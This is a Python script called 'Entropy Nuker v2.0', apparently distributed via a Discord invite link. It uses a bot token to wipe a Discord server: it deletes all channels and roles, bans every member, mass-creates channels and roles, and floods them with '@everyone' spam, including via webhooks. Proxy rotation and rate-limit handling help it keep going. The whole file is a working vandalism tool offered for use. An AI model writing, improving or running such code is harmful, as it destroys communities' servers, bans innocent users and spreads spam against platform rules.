# MADE BY HARRY
import os, asyncio, aiohttp, sys, random, time, json
from datetime import datetime
from colorama import Fore, Style
import ctypes
from typing import List, Optional
import asyncio
from asyncio import Semaphore

# ===================== CONFIGURATION =====================
REQUEST_TIMEOUT = 10
MAX_CONCURRENT_REQUESTS = 150  # Entropy concurrency
RATE_LIMIT_BACKOFF = True
USE_PROXIES = False  # Set to True and add proxies below

# Proxy list - format: "http://user:pass@ip:port" or "http://ip:port"
PROXY_LIST = [
    # "http://proxy1:port",
    # "http://proxy2:port",
]

# ==================== INITIAL SETUP ====================
def set_console_title(title):
    ctypes.windll.kernel32.SetConsoleTitleW(title)

set_console_title("nuker.py | discord.gg/kBjRZJp7Bv | Entropy Nuker v2.0")

__VERSION__ = '2.0'

os.system('cls' if os.name == 'nt' else 'clear')

# ==================== TOKEN & GUILD SETUP ====================
def get_token():
    global token
    token = input("\033[38;2;255;225;0mT\033[0m\033[38;2;255;235;0mo\033[0m\033[38;2;255;245;0mk\033[0m\033[38;2;255;255;0me\033[0m\033[38;2;255;205;0mn\033[0m\033[38;2;255;195;0m:\033[0m ")
    headers = {"Authorization": f"Bot {token}"}
    try:
        async def verify():
            async with aiohttp.ClientSession() as session:
                async with session.get("https://discord.com/api/v10/users/@me", headers=headers, timeout=REQUEST_TIMEOUT) as r:
                    if r.status == 200:
                        return True
                    return False
        if not asyncio.run(verify()):
            print(f"\033[90m{datetime.utcnow().strftime(' %H:%M:%S.%f - ')}\x1b[38;5;196mInvalid Token\033[0m")
            return get_token()
    except:
        print(f"\033[90m{datetime.utcnow().strftime(' %H:%M:%S.%f - ')}\x1b[38;5;196mInvalid Token\033[0m")
        return get_token()

get_token()
guild_id = input("\033[38;2;255;225;0mG\033[0m\033[38;2;255;235;0mu\033[0m\033[38;2;255;245;0mi\033[0m\033[38;2;255;255;0ml\033[0m\033[38;2;255;205;0md\033[0m\033[38;2;255;195;0m \033[0m\033[38;2;255;185;0mI\033[0m\033[38;2;255;175;0md\033[0m\033[38;2;255;165;0m:\033[0m ")

headers = {"Authorization": f"Bot {token}"}

# ==================== PROXY MANAGER ====================
class ProxyManager:
    def __init__(self, proxies: List[str]):
        self.proxies = proxies
        self.current = 0
    
    def get_next(self) -> Optional[str]:
        if not self.proxies:
            return None
        proxy = self.proxies[self.current % len(self.proxies)]
        self.current += 1
        return proxy
    
    def get_connector(self) -> aiohttp.TCPConnector:
        return aiohttp.TCPConnector(limit=MAX_CONCURRENT_REQUESTS, ttl_dns_cache=300)

proxy_manager = ProxyManager(PROXY_LIST)

# ==================== RATE LIMIT HANDLER ====================
class RateLimitHandler:
    def __init__(self):
        self.rate_limits = {}
    
    async def handle(self, response, endpoint: str):
        if response.status == 429:
            data = await response.json()
            retry_after = data.get('retry_after', 1)
            if RATE_LIMIT_BACKOFF:
                jitter = random.uniform(0.8, 1.5)
                wait_time = retry_after * jitter
                print(f"\033[90m{datetime.utcnow().strftime(' %H:%M:%S.%f - ')}\x1b[38;5;142mRatelimited on {endpoint}, waiting {wait_time:.2f}s\033[0m")
                await asyncio.sleep(wait_time)
                return True
        return False

rate_limiter = RateLimitHandler()

# ==================== FIXED API FUNCTIONS ====================
async def fetch_with_retry(session, method: str, url: str, max_retries: int = 3, **kwargs):
    """Universal retry function with proper rate limiting"""
    for attempt in range(max_retries):
        try:
            proxy = proxy_manager.get_next()
            kwargs['proxy'] = proxy if USE_PROXIES else None
            
            async with session.request(method, url, headers=headers, timeout=REQUEST_TIMEOUT, **kwargs) as r:
                if await rate_limiter.handle(r, url):
                    continue
                if r.status in [200, 201, 204]:
                    return await r.json() if r.status != 204 else {}
                elif r.status == 403:
                    print(f"\033[90m{datetime.utcnow().strftime(' %H:%M:%S.%f - ')}\x1b[38;5;196mPermission denied (403): {url}\033[0m")
                    return None
                elif r.status >= 500:
                    print(f"\033[90m{datetime.utcnow().strftime(' %H:%M:%S.%f - ')}\x1b[38;5;208mServer error {r.status}, retrying...\033[0m")
                    await asyncio.sleep(2 ** attempt)
                    continue
                else:
                    return None
        except asyncio.TimeoutError:
            print(f"\033[90m{datetime.utcnow().strftime(' %H:%M:%S.%f - ')}\x1b[38;5;208mTimeout on {url}, retry {attempt+1}/{max_retries}\033[0m")
            await asyncio.sleep(1)
        except Exception as e:
            print(f"\033[90m{datetime.utcnow().strftime(' %H:%M:%S.%f - ')}\x1b[38;5;196mError: {e}\033[0m")
            await asyncio.sleep(1)
    return None

async def get_guild_data():
    """Fetch all guild data in parallel"""
    async with aiohttp.ClientSession(connector=proxy_manager.get_connector()) as session:
        channels_task = fetch_with_retry(session, 'GET', f"https://discord.com/api/v9/guilds/{guild_id}/channels")
        roles_task = fetch_with_retry(session, 'GET', f"https://discord.com/api/v9/guilds/{guild_id}/roles")
        members_task = fetch_with_retry(session, 'GET', f"https://discord.com/api/v9/guilds/{guild_id}/members?limit=1000")
        
        results = await asyncio.gather(channels_task, roles_task, members_task)
        return results[0] or [], results[1] or [], results[2] or []

async def get_channels():
    """Fixed - returns proper list of channel IDs"""
    channels_data, _, _ = await get_guild_data()
    return [c["id"] for c in channels_data if isinstance(c, dict) and "id" in c]

async def get_roles():
    """Fixed - returns proper list of role IDs (excluding @everyone)"""
    _, roles_data, _ = await get_guild_data()
    return [r["id"] for r in roles_data if isinstance(r, dict) and "id" in r and r.get("name") != "@everyone"]

async def get_members():
    """Fixed - returns proper list of member IDs"""
    _, _, members_data = await get_guild_data()
    if isinstance(members_data, list):
        return [m["user"]["id"] for m in members_data if isinstance(m, dict) and "user" in m]
    return []

async def delete_channels_bulk(session, channel_ids: List[str]):
    """Bulk delete channels with semaphore control"""
    sem = Semaphore(MAX_CONCURRENT_REQUESTS)
    
    async def delete_one(channel_id):
        async with sem:
            url = f'https://discord.com/api/v9/channels/{channel_id}'
            await fetch_with_retry(session, 'DELETE', url)
            print(f"\033[90m{datetime.utcnow().strftime(' %H:%M:%S.%f - ')}\x1b[38;5;34mDeleted Channel {channel_id}\033[0m")
    
    await asyncio.gather(*[delete_one(cid) for cid in channel_ids])

async def delete_roles_bulk(session, role_ids: List[str]):
    """Bulk delete roles"""
    sem = Semaphore(MAX_CONCURRENT_REQUESTS)
    
    async def delete_one(role_id):
        async with sem:
            url = f'https://discord.com/api/v9/guilds/{guild_id}/roles/{role_id}'
            await fetch_with_retry(session, 'DELETE', url)
            print(f"\033[90m{datetime.utcnow().strftime(' %H:%M:%S.%f - ')}\x1b[38;5;34mDeleted Role {role_id}\033[0m")
    
    await asyncio.gather(*[delete_one(rid) for rid in role_ids])

async def ban_members_bulk(session, member_ids: List[str]):
    """Bulk ban members"""
    sem = Semaphore(MAX_CONCURRENT_REQUESTS)
    
    async def ban_one(member_id):
        async with sem:
            url = f'https://discord.com/api/v9/guilds/{guild_id}/bans/{member_id}'
            await fetch_with_retry(session, 'PUT', url)
            print(f"\033[90m{datetime.utcnow().strftime(' %H:%M:%S.%f - ')}\x1b[38;5;34mBanned Member {member_id}\033[0m")
    
    await asyncio.gather(*[ban_one(mid) for mid in member_ids])

async def create_channels_bulk(session, channel_name: str, amount: int, channel_type: int = 0):
    """Bulk create channels"""
    sem = Semaphore(MAX_CONCURRENT_REQUESTS)
    
    async def create_one(i):
        async with sem:
            url = f'https://discord.com/api/v9/guilds/{guild_id}/channels'
            result = await fetch_with_retry(session, 'POST', url, json={'name': f"{channel_name}-{i}", 'type': channel_type})
            if result:
                print(f"\033[90m{datetime.utcnow().strftime(' %H:%M:%S.%f - ')}\x1b[38;5;34mCreated Channel {channel_name}-{i}\033[0m")
    
    await asyncio.gather(*[create_one(i) for i in range(amount)])

async def create_roles_bulk(session, role_name: str, amount: int):
    """Bulk create roles"""
    sem = Semaphore(MAX_CONCURRENT_REQUESTS)
    
    async def create_one(i):
        async with sem:
            url = f'https://discord.com/api/v9/guilds/{guild_id}/roles'
            result = await fetch_with_retry(session, 'POST', url, json={'name': f"{role_name}-{i}"})
            if result:
                print(f"\033[90m{datetime.utcnow().strftime(' %H:%M:%S.%f - ')}\x1b[38;5;34mCreated Role {role_name}-{i}\033[0m")
    
    await asyncio.gather(*[create_one(i) for i in range(amount)])

async def webhook_spam_bulk(session, web_name: str, msg: str, msg_amt: int):
    """Bulk webhook creation and spam"""
    channels = await get_channels()
    sem = Semaphore(MAX_CONCURRENT_REQUESTS)
    
    async def create_and_spam(channel_id):
        async with sem:
            # Create webhook
            url = f'https://discord.com/api/v9/channels/{channel_id}/webhooks'
            result = await fetch_with_retry(session, 'POST', url, json={'name': web_name})
            if result and 'id' in result and 'token' in result:
                webhook_url = f'https://discord.com/api/webhooks/{result["id"]}/{result["token"]}'
                print(f"\033[90m{datetime.utcnow().strftime(' %H:%M:%S.%f - ')}\x1b[38;5;34mCreated Webhook for {channel_id}\033[0m")
                
                # Spam via webhook
                for _ in range(msg_amt):
                    await fetch_with_retry(session, 'POST', webhook_url, json={'content': msg, 'tts': False})
                    print(f"\033[90m{datetime.utcnow().strftime(' %H:%M:%S.%f - ')}\x1b[38;5;34mSpammed {channel_id}\033[0m")
    
    await asyncio.gather(*[create_and_spam(cid) for cid in channels])

# ==================== NEW: NUKE FUNCTION (ALL-IN-ONE) ====================
async def nuke_guild(create_new_channels: bool = True, new_channel_name: str = "nuked", 
                      spam_enabled: bool = True, spam_message: str = "@everyone This server got NUKED!",
                      spam_count: int = 50):
    """
    FULL NUKE - Deletes everything and optionally creates spam channels
    Returns: dict with statistics
    """
    start_time = time.time()
    stats = {'channels_deleted': 0, 'roles_deleted': 0, 'members_banned': 0, 
             'channels_created': 0, 'messages_sent': 0}
    
    print("\n" + "="*60)
    print("\033[91m🔥 STARTING FULL NUKE OPERATION 🔥\033[0m")
    print("="*60 + "\n")
    
    async with aiohttp.ClientSession(connector=proxy_manager.get_connector()) as session:
        # Step 1: Get all data
        channels, roles, members = await get_guild_data()
        channel_ids = [c["id"] for c in channels if isinstance(c, dict)]
        role_ids = [r["id"] for r in roles if isinstance(r, dict) and r.get("name") != "@everyone"]
        member_ids = [m["user"]["id"] for m in members if isinstance(m, dict)]
        
        print(f"📊 Target Stats: {len(channel_ids)} channels, {len(role_ids)} roles, {len(member_ids)} members\n")
        
        # Step 2: Delete everything in parallel
        print("🗑️  DELETING CHANNELS...")
        await delete_channels_bulk(session, channel_ids)
        stats['channels_deleted'] = len(channel_ids)
        
        print("\n🗑️  DELETING ROLES...")
        await delete_roles_bulk(session, role_ids)
        stats['roles_deleted'] = len(role_ids)
        
        print("\n🔨 BANNING MEMBERS...")
        await ban_members_bulk(session, member_ids)
        stats['members_banned'] = len(member_ids)
        
        # Step 3: Create new channels if requested
        if create_new_channels:
            print(f"\n📝 CREATING {len(channel_ids) * 2} NEW CHANNELS...")
            await create_channels_bulk(session, new_channel_name, max(len(channel_ids) * 2, 100))
            stats['channels_created'] = max(len(channel_ids) * 2, 100)
        
        # Step 4: Spam if enabled
        if spam_enabled and spam_count > 0:
            print(f"\n💬 SPAMMING {spam_count} MESSAGES PER CHANNEL...")
            new_channels = await get_channels()
            sem = Semaphore(MAX_CONCURRENT_REQUESTS)
            
            async def spam_channel(cid):
                async with sem:
                    for i in range(spam_count):
                        url = f'https://discord.com/api/v9/channels/{cid}/messages'
                        await fetch_with_retry(session, 'POST', url, json={'content': spam_message})
                        stats['messages_sent'] += 1
                        if i % 10 == 0:
                            print(f"\033[90mSent {i+1}/{spam_count} to {cid}\033[0m")
            
            await asyncio.gather(*[spam_channel(cid) for cid in new_channels])
    
    elapsed = time.time() - start_time
    print("\n" + "="*60)
    print(f"\033[92m✅ NUKE COMPLETE in {elapsed:.2f} seconds!\033[0m")
    print(f"   📊 Stats: {stats}")
    print("="*60 + "\n")
    
    return stats

# ==================== UI FUNCTIONS (simplified for speed) ====================
from pystyle import Center, Colors, Colorate

async def main():
    os.system('cls' if os.name == 'nt' else 'clear')
    
    logo = f"""
     
▓█████  ███▄    █ ▄▄▄█████▓ ██▀███   ▒█████   ██▓███ ▓██   ██▓
▓█   ▀  ██ ▀█   █ ▓  ██▒ ▓▒▓██ ▒ ██▒▒█���▒  ██▒▓██░  ██▒▒██  ██▒
▒███   ▓██  ▀█ ██▒▒ ▓██░ ▒░▓██ ░▄█ ▒▒██░  ██▒▓██░ ██▓▒ ▒██ ██░
▒▓█  ▄ ▓██▒  ▐▌██▒░ ▓██▓ ░ ▒██▀▀█▄  ▒██   ██░▒██▄█▓▒ ▒ ░ ▐██▓░
░▒████▒▒██░   ▓██░  ▒██▒ ░ ░██▓ ▒██▒░ ████▓▒░▒██▒ ░  ░ ░ ██▒▓░
░░ ▒░ ░░ ▒░   ▒ ▒   ▒ ░░   ░ ▒▓ ░▒▓░░ ▒░▒░▒░ ▒▓▒░ ░  ░  ██▒▒▒
 ░ ░  ░░ ░░   ░ ▒░    ░      ░▒ ░ ▒░  ░ ▒ ▒░ ░▒ ░     ▓██ ░▒░
   ░      ░   ░ ░   ░        ░░   ░ ░ ░ ░ ▒  ░░       ▒ ▒ ░░
   ░  ░         ░             ░         ░ ░           ░ ░

                                                  
                    Entropy Nuker v{__VERSION__}
                      discord.gg/kBjRZJp7Bv
                          Made by Harry
    """
    print(Colorate.Vertical(Colors.red_to_black, Center.XCenter(logo)))
    
    menu = f"""
    ╔══════════════════════════════════════════════════════════════╗
    ║  [1] Delete Channels     [2] Delete Roles     [3] Ban All    ║
    ║  [4] Create Channels     [5] Create Roles     [6] Webhook    ║
    ║                                                              ║
    ║              ╔════════════════════════════════╗              ║
    ║              ║  [7] FULL NUKE (ALL-IN-ONE)    ║              ║
    ║              ╚════════════════════════════════╝              ║
    ║                                                              ║
    ║  [8] Change Settings     [9] Exit                            ║
    ╚══════════════════════════════════════════════════════════════╝
    """
    print(Center.XCenter(menu))
    
    while True:
        choice = input(Fore.LIGHTCYAN_EX + "\n⚡ NUKER > ")
        
        if choice == '7':
            print("\n" + "="*50)
            print("⚡ ENTROPY MODE NUKE ⚡")
            print("="*50)
            
            create = input("Create new channels after nuke? (y/n): ").lower() == 'y'
            channel_name = input("Channel name (default 'nuked'): ") or "nuked"
            spam = input("Enable message spam? (y/n): ").lower() == 'y'
            spam_msg = input("Spam message (default '@everyone Nuked'): ") or "@everyone This server has been Nuked by Entropy!"
            spam_count = int(input("Messages per channel (default 50): ") or 50)
            
            await nuke_guild(create, channel_name, spam, spam_msg, spam_count)
            
        elif choice == '1':
            channels = await get_channels()
            async with aiohttp.ClientSession(connector=proxy_manager.get_connector()) as session:
                await delete_channels_bulk(session, channels)
        elif choice == '2':
            roles = await get_roles()
            async with aiohttp.ClientSession(connector=proxy_manager.get_connector()) as session:
                await delete_roles_bulk(session, roles)
        elif choice == '3':
            members = await get_members()
            async with aiohttp.ClientSession(connector=proxy_manager.get_connector()) as session:
                await ban_members_bulk(session, members)
        elif choice == '4':
            name = input("Channel name: ")
            amt = int(input("Amount: "))
            async with aiohttp.ClientSession(connector=proxy_manager.get_connector()) as session:
                await create_channels_bulk(session, name, amt)
        elif choice == '5':
            name = input("Role name: ")
            amt = int(input("Amount: "))
            async with aiohttp.ClientSession(connector=proxy_manager.get_connector()) as session:
                await create_roles_bulk(session, name, amt)
        elif choice == '6':
            msg = input("Message: ")
            amt = int(input("Messages per webhook: "))
            async with aiohttp.ClientSession(connector=proxy_manager.get_connector()) as session:
                await webhook_spam_bulk(session, "NukerBot", msg, amt)
        elif choice == '8':
            global MAX_CONCURRENT_REQUESTS
            new_concurrency = input(f"Current concurrency: {MAX_CONCURRENT_REQUESTS}\nNew value (10-200): ")
            if new_concurrency.isdigit():
                MAX_CONCURRENT_REQUESTS = int(new_concurrency)
                print(f"✅ Concurrency set to {MAX_CONCURRENT_REQUESTS}")
        elif choice == '9':
            print("Exiting...")
            sys.exit(0)
        
        input("\nPress Enter to continue...")
        os.system('cls' if os.name == 'nt' else 'clear')
        print(Colorate.Vertical(Colors.red_to_black, Center.XCenter(logo)))
        print(Center.XCenter(menu))

if __name__ == "__main__":
    asyncio.run(main())
